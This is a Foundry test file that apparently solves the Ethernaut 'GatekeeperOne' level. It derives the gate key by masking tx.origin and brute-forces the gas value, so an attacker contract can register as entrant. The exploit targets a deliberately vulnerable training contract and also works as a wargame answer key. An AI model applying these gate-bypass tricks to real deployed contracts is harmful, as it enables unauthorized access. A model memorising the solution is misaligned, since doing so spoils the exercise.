//SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

import "../../src/levels/Level13_GateKeeperOne.sol";
import "../../src/levels/GatekeeperOneAttacker.sol";

contract Level13Test is Test {
    GatekeeperOne public gatekeeperone;
    GatekeeperOneAttacker public attacker;

    function setUp() public {
        gatekeeperone = new GatekeeperOne();
        attacker = new GatekeeperOneAttacker(address(gatekeeperone));
    }

    function test_Exploit() public {
        bytes8 key = bytes8(uint64(uint160(tx.origin)) & 0xFFFFFFFF0000FFFF);
        //brute force gas calculation
        for (uint256 i = 0; i <= 8191; i++) {
            try attacker.attack{gas: 8191 * 3 + i}(key) {
                break;
            } catch {
                continue;
            }
        }

        assertEq(gatekeeperone.entrant(), tx.origin, "test Failed");
    }
}
